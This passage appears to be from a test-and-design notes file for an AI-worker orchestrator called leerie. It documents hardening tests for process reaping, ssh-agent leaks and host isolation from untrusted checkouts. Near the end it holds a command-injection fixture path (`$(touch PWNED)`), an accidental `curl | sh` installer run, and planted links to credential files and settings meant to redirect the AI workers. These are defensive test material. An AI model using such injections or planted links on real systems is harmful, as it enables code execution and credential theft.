   `SYMPTOM_DID_NOT_REPRODUCE` case ONLY — `NO_SYMPTOM_EVIDENCE` is worker
   hygiene and a summary line that fires every run is how a warning stops
   being read. So is `SYMPTOM_NOT_ATTEMPTED` (#679): `outcome` is a
   three-value enum because a bool `reproduced` forced an implementer that
   never ran the base ("confirmed the defect by reading the code") to answer
   `false`, which reported a confirmed, fixed defect as "may already have
   been fixed" and counted toward the no-work exit. Not tried is not absent:
   `test_an_unattempted_base_is_its_own_finding_not_a_stale_one` pins the
   code, and `tests/test_symptom_absent_ends_no_work.py`'s
   `test_only_a_base_that_was_run_can_end_the_run_as_no_work` drives the real
   check's output through the real wave loop with disagreeing inputs —
   `not_attempted` runs every wave and never asks the falsifier,
   `did_not_reproduce` on the same plan ends as no work.
2. **"The new tests fail on base" is NOT this and is worthless** —
   measured on that run all four findings' tests already failed on base (9
   of 13 for one), because a new test against absent code trivially
   fails; the field therefore asks for a command and an observation, not a
   bare boolean.
3. **Scoped by the planner's `fixes_reported_symptom` declaration**, never
   by the subtask's id — that was the original design and it produced 10
   of 10 false positives, because `_repair_prescribed_commands` mints ids
   from the HOST subtask's domain and a merge re-homes a `feat-` subtask
   under a surviving `bugfix-` id. *Language-to-JSON* is usually read as
   being about prose, but an identifier is a string too. The `sid` still
   comes from the ORCHESTRATOR, never from the worker's echoed
   `result["subtask_id"]` — nothing in the module cross-checks that echo,
   which is precisely why the id is not the scope signal. Taking the sid
   string rather than the subtask dict also removes a `None`-dereference
   by construction, and neither this check nor `check_implementer_output`
   coerces a bad argument (`sid or ""`, `subtask or {}`): both shapes
   swallow a contract violation and leave the check silently disabled —
   measured, an empty subtask dict makes `NO_PLANNED_FILES_TOUCHED` unable
   to fire — so both raise instead, each pinned by its own non-coercion
   test.
4. **Advisory to the subtask, not to the run** (#575).
   `tests/test_symptom_absent_ends_no_work.py` drives the real
   `phase_execute` wave loop, `_falsify_satisfied_drops` and
   `_finish_no_work_run` on a real `State`: when every fix subtask settles
   with `SYMPTOM_DID_NOT_REPRODUCE`, the base falsifier keeps none and the
   held-out sets show no work on HEAD, the run ends `no_work` before the
   next wave, nothing to push, worktrees cleaned. It keeps going when the
   falsifier shows one criterion unmet on the base, when valid held-out
   sets failed on the run's start, when no set was written, when only one
   of three fix subtasks reported it (the issue's own run), and when the
   plan has no fix subtask. A planning-time falsifier on the same base is
   reused, never re-sampled, and a decision to go on is made once: the
   held-out sets and the falsifier run once across the remaining waves. The shared held-out predicate
   (`_held_out_shows_no_work_on_head`) also counts every set discarded
   `fixed_on_head_by_execution` — without that, `_acceptance_passes_on_head`
   answers False for exactly the evidence an absent symptom produces, at
   planning time too. `_run_phases` is driven past planning to show it
   stops after a no-work end of execution (no delivery stage, no finalize)
   and still runs both otherwise. Mutations (each alone): the
   `phase_execute` hook removed fails 5 tests, the predicate reverted fails
   5, the falsifier call removed fails 4, the decide-once short-circuit
   removed fails 1, `_run_phases`' early return removed fails 1. A run this
   exit ends with an `unconverged` outcome (a non-fix subtask did not
   converge) has `completed_waves < len(waves)` and no `no_work_required`,
   and is still finished: `_derive_run_status` reads it `done`, not the
   auto-resumable `incomplete` (here and in `tests/test_derive_run_status.py`;
   removing that exemption fails one test in each file).

The same change wired `check_production_evidence` into
`_run_final_conformance` — #197 wired the per-subtask site and missed the
whole-tree pass, which is the last gate before a run is declared done and
the one that certified four inert fixes at confidence 8.5. It runs after
`_validate_conformance_result` so a shape-rejected payload is not also
reported as missing a field.

## Memory-OOM naming and PID reaping

Memory-OOM naming (DESIGN §6 *Detecting memory OOM*) — the `empty_handoff`
seam that prefers a worker's named OOM cause (offending command +
`memory.max`) over `_validate_result`'s generic "checkpoint ... does not
exist" text — is pinned end-to-end through `_settle_subtask` in
`tests/test_oom_naming.py`: both empty_handoff branches (the no-commits
`fail()` path and the has-commits rescue path that keeps the diff and logs
instead of discarding it) surface the named cause when
`_run_implementer`'s synthesized `incomplete-handoff` envelope carries
one, including the `--worker-memory-max` / `--max-parallel` remediation
pointer; a healthy no-op empty_handoff (no named cause) does not fabricate
an "OOM-killed" message.

Mid-run PID reaping (DESIGN §6 *Mid-run PID reaping*) is tested in
`tests/test_signal_cleanup.py`: `_reparented_orphans` selects only
alive+ppid==1+old PIDs sorted oldest-first (stubbed ps); `_poll_loop` reaps
only at ≥90% pressure and stops below 75% (hysteresis); below 90% is a
byte-identical no-op; attached (ppid!=1) PIDs are never reaped; and a
structural guard pins `cgroup_sid: str | None = None` on
`_DescendantTracker.__init__` so the 3 pre-existing direct-constructor call
sites remain compatible after the parameter was added.

The age floor is **two-tier** (DESIGN §6 *the critical tier*), so "young
PIDs are never reaped" holds only in the normal tier: below
`_PID_REAP_CRITICAL_WATER` a young orphan is protected by the 60 s floor
(`test_poll_loop_young_orphan_not_reaped`, which monkeypatches the
critical water *up* so that tier is reachable at all — the shipped
constants are equal at 0.90), and at or above it the floor drops to
`_PID_REAP_CRITICAL_AGE_SEC` (5 s) and the same orphan **is** reaped
(`test_poll_loop_young_orphan_reaped_at_critical_pressure`). The critical
tier is the fix for the measured burst case: a leak saturates `pids.max`
faster than the 60 s floor lets anything become eligible, so the reaper
armed, found an empty candidate list, and watched the worker die (run
879defae, wave 2). Reverting the tier fails that test with
`assert 900 in []` — the empty list *is* the production bug.

Four of these tests were previously **vacuous**: they stubbed
`_cgroup_stat` with a 3-tuple while `_poll_loop` unpacks 4, so the
`ValueError` skipped the entire reaping branch and they passed against
code that never ran — including `test_poll_loop_reaps_above_high_water`,
which additionally asserted only after `stop_and_reap()` (that path
SIGKILLs `_seen` wholesale, so it passed without any mid-run reap firing).
Both traps are fixed and pinned; snapshot `killed` *before*
`stop_and_reap` in any new test here.

A reaped descendant is the process that was observed (DESIGN §6 *A reaped
descendant is the process that was observed, and the count is what was
alive*; #712) is pinned on real processes in `tests/test_signal_cleanup.py`:
`test_stop_and_reap_counts_only_the_survivor_not_every_command_run` (a worker
runs three short commands and backgrounds one survivor; the reap returns
exactly 1 — origin/main's lifetime set returned more than 1, 4 in one run —
and the survivor dies),
`test_stop_and_reap_never_signals_a_pid_now_naming_another_process` and
`test_mid_run_reaper_never_signals_a_pid_now_naming_another_process` (a live
unrelated process recorded under a start time it does not have — the shape
of a reissued PID — survives both the exit reap and an armed critical-tier
mid-run reap; recorded under its real start time it is reaped), and
`test_proc_start_time_is_the_live_processes_stat_field_22`. Putting
origin/main's `_DescendantTracker` back fails the first three. The poll-loop
tests stub `_proc_start_time` and record kills through `_signal_observed`,
since a fake PID is no process and the identity check would forget it.

Zombie reaping (DESIGN §6 *Zombie reaping* — the container PID 1 is
`runuser`/idle `sleep`, not a reaping init, so orphaned git/ssh-agent
descendants would pile up as `<defunct>` against `pids.max`) is tested in
`tests/test_subreaper.py`: `_become_subreaper` is a bool-returning no-op
off Linux and (Linux-guarded) sets the flag verifiable via
`prctl(PR_GET_CHILD_SUBREAPER)`; `_zombie_reaper` (Linux-guarded) reaps an
orphaned exited child so it's no longer a zombie and survives having no
children.

The load-bearing race test is
`test_zombie_reaper_does_not_steal_unregistered_subprocess_status`: it
spawns 40 short-lived asyncio children with the reaper hot at 1ms and
**registers nothing**, asserting every child reports its true code (7),
not a fabricated 255. Registering would defeat the test's purpose — the
production failure is a pid that is unregistrable *by construction*,
sitting in the window between `fork()` and asyncio's `os.pidfd_open()`.
The old design (scan `/proc` for state==Z + ppid==getpid, minus
`_ASYNCIO_MANAGED_PIDS`) passed a test that registered the pid *before*
starting the reaper — a sequencing production never provides — while
taking `preflight`'s own `git config` pid on 40/40 real runs. Safety now
comes from `_REAPABLE_PIDS`, an allowlist populated by `_mark_reapable`.
Paired with `test_zombie_reaper_still_reaps_a_recorded_orphan` (a reaper
that reaps nothing is not a fix, it is a disabled reaper) and three
source-coupling guards: the reaper's source contains no
`/proc`/`listdir`/`_orphan_zombie_children` (docstring stripped via `ast`
first, since it *describes* the forbidden scan), `_DescendantTracker._poll_loop`
calls `_mark_reapable` (the fix is inert without the wiring), and
`_mark_reapable` never admits an `_ASYNCIO_MANAGED_PIDS` member; plus a
`_reparented_orphans`-accepts-`ppid==getpid` test, and source-coupling
guards that `main()` calls `_become_subreaper()` and `_orchestrate()`
spawns+cancels `_zombie_reaper`.

`_orchestrate()`'s own `finally` block (leerie:32599-32660 — cancels
`sampler_task`/`reaper_task` and, when `force_strict_output` is set, stops
`_StrictOutputProxy`) is bounded end-to-end in
`tests/test_orchestrate_cleanup_bound.py`: `_memory_sampler`/`_zombie_reaper`
are replaced with a `while True: await asyncio.sleep(9999)` double so only
prompt cancellation (not a short default `interval_sec`) lets
`asyncio.run(_orchestrate(...))` return, across all 4 combinations of
`_run_phases` returning normally vs. raising `WorkerError`, and plain vs.
`force_strict_output=True` (which additionally asserts `_STRICT_PROXY` is
cleared). The wall-clock ceiling is backstopped by a `SIGALRM`-based hard
timeout rather than `asyncio.wait_for`, since `wait_for`'s own cancellation
lands inside the same `contextlib.suppress(asyncio.CancelledError)` the
regression class already defeats and would hang right along with it. An
`entered` list asserts each double actually reached its sleep before being
cancelled, so a double cancelled pre-schedule can't pass the test
vacuously.

## PENDING_ISSUES.md follow-up surfaces

Three further surfaces arrived with the `PENDING_ISSUES.md` work order,
catalogued here because their traps are not obvious from the test names.

`tests/test_duplicate_provider_merge_routing.py` (7 tests) pins that
`check_duplicate_providers`' detections are routed into a **merge**
resolution and never a drop — the transitive `survivor_of` chase is safe
for a merge (intent carries forward) and silently destroys a live subtask
for a drop, which is the hazard `_apply_multidrop` documents above. The
floor had been advisory only: measured across the run corpus, **4 of 5
runs where it fired applied zero resolutions**, one of them with 35
detections and no action.

`tests/test_recursive_decompose_parallel.py` (4 tests) pins that
`phase_plan`'s expansion loop — previously a plain sequential `await`,
measured at ~0.7x parallelism — now bounds concurrency with the
**existing** `_gather_or_cancel` while preserving `decompose_snapshot`'s
per-completion write, including the `list(leaves)` copy that keeps a
later crash from mutating an already-taken snapshot (the aliasing class
`test_checkpoint_aliasing.py` exists for).

`tests/test_require_fly_ssh_isolation.py` (10 tests) pins
`_leerie_fly_agent_ensure`'s reuse predicate, whose exit codes are the
whole point: `ssh-add -l` returns **1** for a reachable-but-keyless agent,
**0** with a key, **2** for a dead socket (verified live). Treating rc 1
like rc 2 `rm -f`s a live agent's socket out from under it, orphaning the
process — which is the leak. The `-t 24h` on spawn bounds the
**identities**, not the agent process, so it is not an orphan mitigation;
see `scripts/remote/lib.sh`'s comment. Two of them run the function under
the launcher's own `set` line (read from `leerie`): a real keyless agent
(`ssh-add -l` rc 1) is reused and the caller continues — a bare `ssh-add -l`
under `set -e` had ended the launcher there silently, leaking
`.spawn.lock` (review r25 M1), while the older tests, which run without
`set -e`, stayed green — and a failed `ssh-agent` spawn returns with a message and no lock.
Its per-test HOME fixture stops that test's agents by PID
(`tests/conftest.py::stop_ssh_agents_under`), not by `pkill -f`.

**No ssh-agent outlives the session.** The Fly seed reaches
`require_fly_ssh`, whose spawn starts leerie's private agent under
`${XDG_CACHE_HOME:-$HOME/.cache}/leerie/agent/`; it daemonizes, and under
the session HOME
nothing stopped it, so `tests/test_re_seed.py`, `tests/test_seed_repo_sh.py`,
`tests/test_seed_inspect_dirs.py` and the seed tests importing their stubs
leaked one agent per pytest session, on CI too. Their seeding subject does
not need the agent: each stub `flyctl` writer also puts a no-op `ssh-agent`
beside it (`tests/stub_helpers.py::_make_stub_ssh_agent`). The controlling
pytest process's `pytest_sessionfinish` (`tests/conftest.py`) fails the
session when any `ssh-agent` whose argv names the agent directory the
product derives (`leerie_agent_dir()`) or the session's base temp
directory (where a test's own `XDG_CACHE_HOME` puts it) is still alive,
and stops it by PID either way. Falsified: with `_make_stub_ssh_agent` writing no stub,
`tests/test_re_seed.py` alone exits 1 naming the agent, and none survives.
The session's `XDG_CACHE_HOME`, `XDG_CONFIG_HOME`, `XDG_DATA_HOME` and
`XDG_STATE_HOME` are set under its HOME, and `_home_is_never_the_users`
fails a test that points one at the user's own home or at the value
inherited from the user's environment (a test's own `tmp_path` is fine):
with an `XDG_CACHE_HOME` inherited from outside, the agent lived beyond the HOME, a leaking session passed and its
agent survived (review round 29 isolation F3).
`tests/test_session_agent_guard.py` (1 test) runs a child session given an
outside `XDG_CACHE_HOME` that starts the agent and does not stop it: the
child session exits 1, the agent was under the child's HOME, and none
survives. What it asserts about the *wording* changed when the per-test guard
below landed: the per-test guard reaches the agent first, so the session
guard's own `conftest: ssh-agent(s)` line is no longer what a reader sees, and
the test now pins that the leak is reported against a NAMED test
(`test_inner.py::test_starts_leeries_agent`) instead. Asserting the session
wording alone would land the fail-fast guard red while the leak was in fact
caught earlier and better.
Falsified: with the conftest before this, the agent's socket is under the
outside directory and the test fails.

**A leak fails the test that caused it, not just the session.** The session
hook above is a poor first responder: under CI's `-n 4` it speaks only after
the full suite (~23 min) and names a PID, not a test — so a leak arrives as
`14188 passed, 161 skipped` plus `exit code 1`, a red check with no test to
click through to — the shape that prompted `_no_ssh_agent_outlives_its_test`,
observed on PR #322's branch runs (whose logs have since expired).
`_no_ssh_agent_outlives_its_test` (`tests/conftest.py`, autouse) closes that:
it fails the leaking test, by nodeid, at that test's own teardown.

It attributes by DIFFING the agents present before and after the `yield`,
never by absolute presence. CI's four xdist workers share one session HOME, so
an agent another worker started is already there when a test begins; blaming
it would fail an innocent test and, worse, stop an agent a legitimate
agent-test is still using (`tests/test_require_fly_ssh_isolation.py`, whose
own agents live under its `/tmp`-based `short_home` rather than
`leerie_agent_dir()`, so the scan cannot reach them either way). Only the
agents that test added are stopped, so one leak fails one test instead of
cascading into every test after it. Measured during development: with a
foreign agent (pid 14) already present and the test spawning its own (pid 16),
the diff yields `[16]` alone.

It scans argv (`ssh_agents_under`), not the `TEST_PROCESS_ENV` marker
`kill_marked` uses, because `ssh-agent` is setgid: `/proc/<pid>/environ` is
EACCES and the marker is unreadable. That is exactly why
`_no_process_outlives_its_test` never caught this leak despite covering every
other stray process.

**A teardown scan must use the import-time bindings.** A scan called from an
autouse fixture's teardown runs BEFORE the test's monkeypatches are undone
(`monkeypatch` is one instance per test, torn down after every fixture set up
later). Looked up at call time, `open` was the stub of
`tests/test_repo_change_warn_default.py::test_fingerprint_never_reads_contents`,
whose `no_open` raises `AssertionError` — which `ssh_agents_under`'s
`except OSError` does not catch, so the scan errored that test's teardown on
`test (3.10)` and `test (3.12)` of run 42177993710 (`1 error`, exit 1, on a
`14188 passed` summary); that run's `test (3.11)` was cancelled before it
could report. `ssh_agents_under` and `stop_ssh_agents_under` therefore read
/proc through `_open`, `_os_listdir`, `_os_isdir` and kill through `_os_kill`,
the bindings `_no_process_outlives_its_test`'s scan already used; both kill
sites suppress `OSError`, not just `ProcessLookupError`, since a stubbed or
permission-denied kill is not a reason to fail a teardown. The bindings sit
above the first scan that uses them, and globals resolve at call time, so both
scans share one set. Note the residual: `ssh_agents_under`'s `/bin/ps`
fallback still calls the live `subprocess.run`, so a test stubbing that at
teardown would blind the fallback the same way — harmless on CI (Linux,
`/proc` present) but not the same guarantee as the `/proc` arm.

**A unit test reached the public internet and ran an installer.**
`tests/test_seed_repo_sh.py::test_seed_repo_fails_when_flyctl_missing` pins
`PATH="/usr/bin:/bin"` to make flyctl absent, which is its premise. Without
`LEERIE_NONINTERACTIVE=1` that premise destroyed itself: `require_flyctl`
(`scripts/remote/lib.sh`) took its auto-install arm instead of its hint arm,
and since `run_bash` passes `input=None` the child inherited pytest's stdin at
EOF, so `_require_flyctl_install`'s `read -r ans` returned empty and
`case "${ans:-Y}"` read it as **yes** (measured: `READ_RC=1 ANS=[]
DECISION=INSTALL`). The test really ran `curl -L https://fly.io/install.sh |
sh`; flyctl was then ON PATH, so `_seed_repo_preflight` passed, control
reached `require_fly_ssh` -> `_leerie_fly_agent_ensure`, and the private agent
it spawns daemonized and outlived the session. The test stayed GREEN
throughout — its assertion was satisfied by flyctl's *auth* failure, not its
absence — so only the session guard's exit 1 showed anything was wrong. This
is the same hazard as the `finalize` dispatch defect recorded further below,
where a local run fell into the Fly path and `require_flyctl` offered to
install flyctl for a run that never touched Fly.

**The class is closed session-wide, not per-test.** Fixing the one test left
the class open: any other test reaching `require_flyctl` repeated it.
`tests/conftest.py` therefore sets `LEERIE_NONINTERACTIVE=1` and
`LEERIE_NO_RUNTIME_INSTALL=1` for every session, at import, before any test
module loads. Both, because lib.sh gates on them separately:
`LEERIE_NO_RUNTIME_INSTALL` skips only the install (`lib.sh:481`), while
`LEERIE_NONINTERACTIVE` also declines the `flyctl auth login` prompt (`:503`).
`setdefault`, so an operator debugging one arm locally can export a different
value, and a test needing the install arm sets it in its own subprocess env.
Deliberately NOT a session-wide no-op `ssh-agent` first on PATH, the other
candidate: `tests/test_require_fly_ssh_isolation.py` needs a REAL agent and
gates on `shutil.which("ssh-agent")`, so a stub ahead of it would silently
hollow out the one file whose subject this is. The env knobs stop the install
that leads to the spawn; `tests/stub_helpers.py::_make_stub_ssh_agent` stays
the per-test tool for stubbing the spawn itself.
`tests/test_no_test_installs_a_runtime.py` (4 tests) keeps it honest, and does
it by EXECUTION rather than by structure: it sources `lib.sh` and runs
`require_flyctl` with flyctl genuinely absent and tripwire `curl`/`wget` stubs
first on PATH that record and fail any call, then pins the hint arm's own
words (`flyctl not found on PATH`), rc 1, an unwritten tripwire log, and no
`fly.io/install.sh` in the output. The other three pin that both knobs are
armed (named separately, since one is not the other), that a child `bash`
inherits them -- the property that makes them load-bearing rather than
decorative -- and that no test asserts the prompting arm, which is the
condition making the default safe. Falsified: with the two `setdefault` lines
removed, 3 of the 4 fail, and the executing one fails showing `Run it now?
[Y/n]` in the captured output -- the prompt firing and taking the install arm.

**This class of failure needs a Linux container to reproduce.** macOS cannot:
the session HOME is `tempfile.mkdtemp`'s `/var/folders/...`, so the agent
socket path measures 109 bytes against `sun_path`'s ~104 and the spawn cannot
bind (`OSError: AF_UNIX path too long`). On CI's `/tmp`-based HOME the same
path is 65 bytes (`/tmp/leerie-test-home-` + `mkdtemp`'s 8 characters +
`/.cache/leerie/agent/ssh-agent.sock`), so it binds and survives. That single
fact is the whole local-green / CI-red split, and it is why
`tests/test_require_fly_ssh_isolation.py` needs its `/tmp`-based `short_home`
fixture. Reproduce on `ubuntu:24.04` carrying CI's dependency set
(`requirements.txt` plus pytest, pytest-cov, pytest-timeout, pytest-xdist,
jsonschema); flyctl is absent from GitHub's `ubuntu-latest` image, so CI takes
the flyctl-absent path above.

**No test writes the user's real `~/.leerie`.** The same hook fails the
session when the user's real `~/.leerie` (`REAL_HOME`) gains a top-level
entry during it: names are listed at conftest's first import and compared at
the end, read only, nothing removed. Empty `logs/` directories under names
such as `ci-old` and `sub` had been found there. `tests/test_session_real_home_guard.py`
(4 tests) runs a child session whose user's home is scratch: one that writes
`~/.leerie/ci-old/logs` there fails naming it and leaves it in place, one
that writes nothing passes. Falsified: with the comparison disabled, the
first test fails. The per-test check refuses an XDG directory at the user's
home and accepts one beneath `tmp_path`; and the session's own temp root is
never the user's place, so with a TMPDIR beneath the user's home the
session HOME and a test's `tmp_path` there are accepted.

`tests/test_resume_push_writes_pr.py` (4 tests) drives the real
`_run_phases` resume of a finished run with only `claude_p` stubbed: a resume
continuing with a push and no `run.json.pr_title` runs `pr_writer` and records
its title (review r25 L1: `resume <id> --push` of a finished `--no-push` run
pushed with the fallback body); a resume continuing without a push, or of a
run whose PR is written, runs no worker; nor does a resume of a run the host
already pushed (`pushed_at` and `pr_url` set, no `pr_title`: its `pr_writer`
failed at finalize and its PR is open with the fallback body; review round
26, I1). Dropping the `pushed_at` check turns that last test red.

`tests/test_leerie_python_is_named.py` (7 tests; DESIGN §6 *Leerie names its
own Python by path*). Measured in `leerie:0.44.1`, a checkout's
`.python-version` chose, through mise's shim, the interpreter of the cgroup
broker and the orchestrator (`container-entry.sh` runs them from `/work`),
and made root install CPython 3.11.18 from the network. A rule over the
entry script's command lines, `collect-subtrees.sh`'s machine payload, the
Fly/EC2 launch wrapper as `seed-common.sh` renders it (AST), and every
subprocess or `exec` call in leerie's own Python (AST) fails a Python
interpreter started by a bare name; the entry test also asserts both
privilege-drop arms exec `/usr/bin/python3` for the broker and the
orchestrator. Two controls prove each scan can fail. Reverting any one of
the three fixed files turns its test red.

`tests/test_host_python_is_isolated.py` (29 tests: 23 functions, two of
them run four times each, over where the operator's `tenacity` is; DESIGN §6
*The host never imports the repository's code* and *The host never runs a
program the checkout chose*, review round 25 I1, round 26 F1 and I2, round
27 isolation I2). A rule over every host-run shell file (the launcher,
`host-finalize.sh`, `install.sh`, `runtime-install.sh`, `scripts/remote/`)
fails any `python3` invocation without `-I`; an anti-vacuity test checks the
scan sees the known calls, and a planted unisolated call proves it can fail.
The reviewer's proof, inverted: the bare-resume pick seam, the
`config --recapture` seam and the launcher's real `NO_PUSH` block run from a
checkout holding planted stdlib-named modules, never run them, and still do
their job. The rebaser seam (as `host-finalize.sh` writes it) and the
recapture seam run from a checkout holding a planted `tenacity.py`, with the
operator's `tenacity` behind a relative `PYTHONPATH` entry, in the user
site, or behind an absolute `PYTHONPATH` entry into the checkout, and must
import the operator's; with only a user-site `.pth` naming the checkout
(an editable install), the interpreter's or none
(`admit_operator_import_paths(exclude)`). The chain synth-merge helper,
given `.`, the checkout itself and an absolute operator entry on
`PYTHONPATH`, imports the operator's `chain.git_ops` and not the
checkout's.

The same file pins that no program the launcher starts runs in the
checkout (round 26 I2). Shims built from shell builtins and absolute paths
stand in front of a bounded list of 29 names, asdf-shaped: each records its
working directory and execs the real program found before the shim
directory went on `PATH`, so none can start another. The launcher's
host-only verbs, run from a checkout whose `.tool-versions` names its own
`python3`, start no shim inside it and never run the plant, and a
`.tool-versions` cannot pick the launcher's own `python3`. The prologue's
shape (`/bin/sh`, `cd /` before `bash` is chosen) is checked, a relative
`--state-dir` and task file still mean the checkout's (the state dir beside
it, since one inside is refused), and `ls-remote` starts `ssh` from `/`,
with a `git -C` control that starts it in the checkout. Static rules reject
a `cd` into the checkout in the host scripts and a `git submodule foreach`
body that runs more than `printf`, require every remote git call in
`host-finalize.sh` and the launcher to go through `_repo_git_from_root` or
`_repo_git_push`, and chain's git runs from `/` naming the repository.

Falsified on the current tree: dropping `-I` from the recapture seam, the
bare-resume seam and the `NO_PUSH` record read turns 8 tests red (the rule,
the three seam tests and the four recapture `tenacity` cases); replacing
both seams' `admit_operator_import_paths(...)` call with `pass` turns 6 red
(every rebaser and recapture case but the two `.pth` ones, which import no
plant either way); replacing only the final drop with a no-op turns the 4
`*_into_checkout` cases red.

`tests/test_leerie_reads_never_follow_links.py` (23 tests: 20 functions;
the credentials test runs twice, the `.claude` settings test three times,
and `test_environ_child` is the `/proc/self/environ` child, skipped unless
its parent runs it; DESIGN §6 *Leerie never reads through a link a
repository holds*, review round 26 I1, round 27 isolation I3 and execution
L2). The primitives refuse a link at the file or on the way, and a listing
keeps only what it reached without one. The reviewer's proof, inverted: a
PR template linked to a credentials file or to `/proc/self/environ` reaches
no `pr_writer` payload, while the committed template does, and a link in
the multi-template directory is not a template. Configuration, the inputs
handed to workers, task references and the task file, a checkpoint named
outside its notes directory and the repository's `.claude` settings are
read never through a link, and a FIFO in a tree repository never blocks the
orchestrator. The launcher refuses a linked `.claude`,
`.claude/settings.json` or `.claude/settings.local.json` (a regular file
passes). No read is unbounded: a 1 TiB sparse checkpoint gets the gate's
error string, `_read_file_safely` of a 1 TiB sparse file returns its
budget, the limit is exact, and a rule requires `limit=` on every reader
call and anchored copy. The rule over the module: every function calling a
raw read primitive is classified (87 names: 58 leerie's own, 10 the
kernel's, 5 the operator's, 10 listings that follow no link, 4 primitives),
and the 39 converted functions call none and decide what to read with no
probe that follows a link (`.is_file()`, `.is_dir()`, `.exists()`,
`os.path.*`, a copy without `src_anchor=`), but for three whose probes only
test existence. Without that second part three converted functions
(`_existing_mise_toml_path`, `_stage_worktree_extras`,
`_copy_task_references`) could revert and stay green (round 27 claims C9);
reverting `_copy_task_references`' anchored copy, or
`_existing_mise_toml_path`'s `_regular_file_beneath`, now turns it red.

Review round 27's host findings (DESIGN §6 *The host never runs a program
the checkout chose*), each proof inverted and live-falsified:
- `tests/test_host_worker_starts_outside_the_tree.py` (4 tests, I1): the real
  `run_rebaser` with an asdf-shaped `claude` shim of builtins and a plant in
  the run branch never runs the plant, starts the CLI outside the worktree
  with `--add-dir <worktree>` and removes its start directory; the prompt
  names the worktree; `_exe_from_root` anchors relative PATH entries at `/`;
  `_host_worker_cwd` refuses a temporary directory inside a tree.
- `tests/test_host_python_is_isolated.py`, 5 of its 29 tests: `config --chat`
  starts its CLI outside the checkout, never through a relative PATH entry
  (I1); every host `fetch` and `pull` carries `--no-recurse-submodules` (a
  rule, its anti-vacuity check and a planted control), and the shipped
  scratch-ref fetch of a commit moving a gitlink starts no `ssh` (I5).
- `tests/test_host_push_starts_only_the_hook_in_the_checkout.py` (7 tests,
  I5): a hooked push starts `ssh` in `/` (the `-C` control starts it in the
  checkout); the operator's hook starts at the top of the work tree with
  git's arguments, its ref lines on stdin and the operator's
  `GIT_CONFIG_PARAMETERS`, still vetoes the push, honours a relative
  `core.hooksPath`, and `--no-verify` still skips it.
- `tests/test_seed_submodule_list_is_nul_delimited.py` (4 tests, I4): a
  submodule path holding a newline and a tab lists no host repository in any
  of the three shipped loops (the line-based control lists it); every bundle
  name is hex, a `'` never reaches the remote shell, and the host and
  machine sides name a bundle the same.
- `tests/test_seed_machine_submodules.py` (5 tests, review r28 exec L2):
  the Fly seed, the Fly inspect-dir seed and the EC2 seed each run their
  real machine script locally, through the existing transport stubs, on a
  checkout holding `libs/we ird<TAB>$(touch PWNED)'q"`, a plain path and a
  submodule with a nested one, with every submodule's own URL deleted
  first. Every submodule, the nested one included, is checked out at the
  host's commit and nothing named `PWNED` appears; a submodule without a
  bundle stays uninitialised; all three scripts embed
  `_seed_machine_submodules`. Falsified: with the old machine scripts 4 of
  the 5 are red (all three seeds exit non-zero, the EC2 one naming the
  deleted URLs it tried to clone, and the shared-snippet pin). Writing it found the
  Fly stub `flyctl` in `tests/test_seed_repo_sh.py` saving each submodule
  bundle with the closing `'` of `sh -c 'cat > …'` in its name, which the
  old machine script hid by cloning the still-reachable source URL.
- `tests/test_host_reads_name_the_checkout.py` (8 tests, exec M1, L1, L3):
  run from `/` with the identity only in the repository, Fly's `seed_auth`
  and EC2's `ec2_seed_auth` ship the repository's identity; a rule forbids a
  host file taking the checkout from its working directory, and every host
  seam that loads the orchestrator is given `USER_REPO`; a seam's log lines
  carry the checkout's name; the launcher refuses a deleted working
  directory. Falsified: reverting the identity reads, one seam's
  `USER_REPO` and the prologue's empty check turns 6 of the 8 red.

`tests/test_repo_config_names_no_location.py` (25 tests: 12 functions;
DESIGN §6 *No host path comes from a repository*, review round 27 isolation
I6). The real launcher, started in a checkout whose `leerie.toml` sets
`log_file`, `state_dir`, `inspect_dirs`, `judge_dir` or `heal_dir`, exits 1
naming each key and its operator-side replacement, and creates neither
`~/.bashrc` nor a state root; a file with only other keys, or a
commented-out key, passes. The reviewer's harness (the resolution block
from `_state_dir_default` through `export LEERIE_LOG_FILE_RESOLVED`, plus
the tee-target check) resolves the default state root and log for a
checkout naming `~/.bashrc` and `.lstate`. The launcher refuses a state root
equal to, inside or above the checkout from the environment and the flag, a
relative one anchored inside it, and a link into it (by real path); a
sibling whose name starts with the checkout's passes. The launcher's key
list is `REPO_CONFIG_OPERATOR_KEYS` (the locations first), `_read_toml_key`
raises for each location key, and neither the orchestrator nor the launcher
spells a read of any operator key.
Falsified: disabling the launcher's refusal turns the 6 key tests red;
making `_state_root_overlaps_checkout` print nothing turns the 8 overlap
tests red; dropping `_read_toml_key`'s guard turns its 5 cases red.

`tests/test_repo_config_chooses_no_authority.py` (17 test functions, 86
cases; DESIGN §6 *A
repository chooses no operator authority*). The real launcher, started on a
fresh run (`--no-push "fix the bug"`) from a checkout whose `leerie.toml`
sets any one of the 25 `REPO_CONFIG_AUTHORITY_KEYS` (`runtime`, the AWS and
`ec2_*` keys, `fly_disk_gb`, `dangerously_*`, the gate `skip_*` keys,
`worker_memory_max`, `worker_pids_max`), exits 1 naming the key with its flag
and env var, runs none of the shimmed `aws`, `flyctl`, `fly`, `nerdctl`,
`ssh`, and creates no state root; repository facts (`effort_*`, `model`,
`max_workers`, `no_push`, `strict_conformer`, `skip_repo_map`, `seed_depth`)
pass. `_read_toml_key` raises for each authority key; every waiver resolver
ignores `<key> = true` in the file and still honours its env var;
`resolve_runtime`, `resolve_worker_pids_max` and `resolve_worker_memory_max`
ignore the file. A checkout settings file git tracks adds nothing to
`_confined_cli_settings` (no `apiKeyHelper`, `permissions` or
`ANTHROPIC_BASE_URL`; logged) while an untracked one does, and a checkout
git cannot read counts as tracked; the launcher's own
`_checkout_file_tracked` / `_operator_claude_settings` /
`detect_bedrock_mode` (extracted by `tests/bedrock_extract.py`) do not enter
Bedrock mode from a tracked `settings.json` or `settings.local.json` and
warn naming the keys, while an untracked one and `~/.claude/settings.json`
still do. Falsified: dropping `runtime` and `skip_acceptance_check` from the
launcher's list turns 4 red (with the list-equality test in
`test_repo_config_names_no_location.py`); giving
`resolve_skip_acceptance_check` its file tier back turns 1 red; treating every
checkout settings file as the operator's in the orchestrator turns 2 red, and
in the launcher 2 red. The Bedrock tests (`test_bedrock_mode.py`), the
settings-layer tests (`test_worker_commands_cannot_reach_the_cli.py`) and
the resolver tests that used to pin a `leerie.toml` tier for these keys now
make their checkout a git repository whose settings are untracked, or
assert the file is never read.
Review round 31 S1 (11 cases): a checkout cloned with
`--recurse-submodules` whose `.claude` is a submodule, and one with a
repository cloned into `.claude` that the superproject's index does not
record, each with both settings files: neither file is a worker's settings
